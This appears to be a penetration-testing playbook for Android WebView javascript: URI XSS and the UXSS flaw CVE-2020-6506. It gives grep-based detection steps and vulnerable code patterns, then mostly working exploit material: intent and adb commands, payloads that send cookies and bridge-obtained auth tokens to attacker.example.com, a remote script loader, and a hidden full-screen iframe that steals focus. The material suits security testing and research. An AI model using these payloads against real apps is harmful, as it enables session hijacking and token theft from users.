# Android WebView javascript: URI XSS and UXSS

## Overview

Android WebView is vulnerable to JavaScript execution when user-controlled input containing `javascript:` URIs reaches `loadUrl()` or `window.open()` without scheme validation. Two paths: (1) exported Activity components load intent-supplied URLs directly into WebView; (2) UXSS (CVE-2020-6506) where cross-origin iframes exploit default `setSupportMultipleWindows(false)` to execute JavaScript in top-level document's origin. Both result in arbitrary JS execution and may escalate via `addJavascriptInterface` bridges.

## Indicators

```bash
# Find exported activities that may load URLs
aapt dump xmltree base.apk AndroidManifest.xml | grep -B5 "exported=\"true\""
aapt dump xmltree base.apk AndroidManifest.xml | grep -A10 "intent-filter"

# Search for loadUrl() consuming intent extras
grep -r "loadUrl\|getStringExtra\|getIntent" --include="*.java" --include="*.kt" decompiled/
grep -r "startsWith\|scheme\|http\|https" --include="*.java" decompiled/ | grep -i "url\|uri"

# CVE-2020-6506: check for setSupportMultipleWindows
grep -r "setSupportMultipleWindows" --include="*.java" --include="*.kt" decompiled_app/
# No result or false = vulnerable

grep -r "setJavaScriptCanOpenWindowsAutomatically\|setAllowUniversalAccessFromFileURLs" decompiled_app/
grep -r "addJavascriptInterface" --include="*.java" --include="*.kt" decompiled_app/
```

Vulnerable code patterns:
```java
// VULNERABLE: no scheme validation
String url = getIntent().getStringExtra("CHECKOUTURL");
webView.loadUrl(url);

// VULNERABLE: default multiple-windows support (false)
webView.getSettings().setJavaScriptEnabled(true);
// setSupportMultipleWindows() never called

// VULNERABLE: Cordova drive-by
webView.getSettings().setJavaScriptCanOpenWindowsAutomatically(true);
webView.getSettings().setAllowUniversalAccessFromFileURLs(true);
```

---

## Variant 1: Exported Activity Loading Intent-Supplied URL

Exported Activity accepts URL via intent extras and passes to `WebView.loadUrl()` without scheme validation. Any installed app or browser can send `javascript:` URI. P2 vulnerability.

### Method 1: Browser via intent: URI

```html
<a href="intent:#Intent;action=com.example.targetapp.activity.iap;S.CHECKOUTURL=javascript:alert(document.cookie);end">
    Click here
</a>
```

### Method 2: Malicious App — Action Intent

```java
Intent intent = new Intent("com.example.targetapp.activity.iap");
intent.putExtra("CHECKOUTURL", "https://attacker.example.com/phish");
startActivity(intent);
```

### Method 3: Explicit Component

```java
Intent intent = new Intent();
intent.setClassName("com.example.targetapp", "com.example.targetapp.activity.iap.LaunchFromIAP");
intent.putExtra("CHECKOUTURL", "javascript:alert(document.cookie)");
intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
startActivity(intent);
```

### ADB Test

```bash
adb shell am start \
  -n com.example.targetapp/.activity.iap.LaunchFromIAP \
  -e CHECKOUTURL "javascript:alert(document.cookie)"

adb shell am start \
  -a com.example.targetapp.activity.iap \
  --es CHECKOUTURL "javascript:alert(1)"
```

### CONFIRM

```bash
aapt dump xmltree base.apk AndroidManifest.xml | grep -A20 "LaunchFromIAP"
grep -r "CHECKOUTURL\|loadUrl" --include="*.java" decompiled/
```

### EXPLOIT

```bash
adb shell am start \
  -n com.example.targetapp/.activity.iap.LaunchFromIAP \
  -e CHECKOUTURL "javascript:document.body.innerHTML='<h1>'+document.cookie+'</h1>'"
```

### POC Exfil Payload

```javascript
javascript:var img=new Image();img.src='https://attacker.example.com/collect?c='+encodeURIComponent(document.cookie);
```

---

## Variant 2: UXSS via javascript: URL in window.open() — CVE-2020-6506

Default `setSupportMultipleWindows()` = `false`. Cross-origin iframe calls `window.open("javascript:PAYLOAD")` → WebView navigates top-level document to that URL → payload executes in top-level origin. Affects WebView 76–83 (fixed in 83.0.4103.106).

**Drive-by condition:** `file://` scheme + `setJavaScriptCanOpenWindowsAutomatically(true)` + `setAllowUniversalAccessFromFileURLs(true)` (Cordova) = zero user interaction.

### Basic UXSS (one click)

```javascript
// In cross-origin iframe
window.open(
  "javascript:var s=document.createElement('script');" +
  "s.src='https://attacker.example.com/payload.js';" +
  "document.body.appendChild(s);"
);
```

### Anchor Trigger

```html
<a target="_blank" href="javascript:document.title=document.cookie">Click me</a>
```

### Hidden Iframe Focus Steal

```html
<iframe src="https://attacker.example.com/uxss-payload-frame.html"
  style="opacity:0;position:absolute;width:100%;height:100%;top:0;left:0;"
  tabindex="0" id="hidden-frame">
</iframe>
<script>document.getElementById('hidden-frame').focus();</script>
```

### UXSS Payload Frame

```html
<script>
  document.addEventListener('keypress', function() {
    window.open(
      "javascript:" +
      "var xhr=new XMLHttpRequest();" +
      "xhr.open('GET','https://attacker.example.com/exfil?d='+encodeURIComponent(document.cookie),true);" +
      "xhr.send();"
    );
  }, { once: true });
</script>
```

### Drive-by Cordova Variant

```html
<script>
  window.open(
    "javascript:document.location='https://attacker.example.com/exfil?c='+encodeURIComponent(document.cookie)"
  );
</script>
```

### Escalation via addJavascriptInterface

```javascript
window.open(
  "javascript:" +
  "var result=window.NativeBridge.getAuthToken();" +
  "var img=new Image();" +
  "img.src='https://attacker.example.com/token?t='+encodeURIComponent(result);"
);
```

### CONFIRM

```bash
grep -r "setSupportMultipleWindows(true)" --include="*.java" --include="*.kt" decompiled_app/
# No results = default false = vulnerable
```

### EXPLOIT

```html
<!-- poc.html — host on HTTPS -->
<iframe src="https://iframe.attacker.example.com/trigger.html"></iframe>
```

```html
<!-- trigger.html — cross-origin -->
<a target="_blank" href="javascript:document.body.style.backgroundColor='red';document.title='UXSS_POC'">
  Tap here
</a>
```

POC: background color change + title update in TOP-LEVEL document confirms cross-origin JS execution.

---

## Key Takeaways

- Exported Activities with intent-filter passing intent extras to `loadUrl()` without scheme+host validation are vulnerable.
- `setSupportMultipleWindows(false)` is default — apps must explicitly call `setSupportMultipleWindows(true)`.
- Cordova/file:// apps face stronger variant — UXSS with zero user interaction.
- `addJavascriptInterface` bridges escalate severity — UXSS reaching Java bridge → native APIs (P1).
- Use DOM payloads over `alert()` — some WebView configs suppress `alert()`.
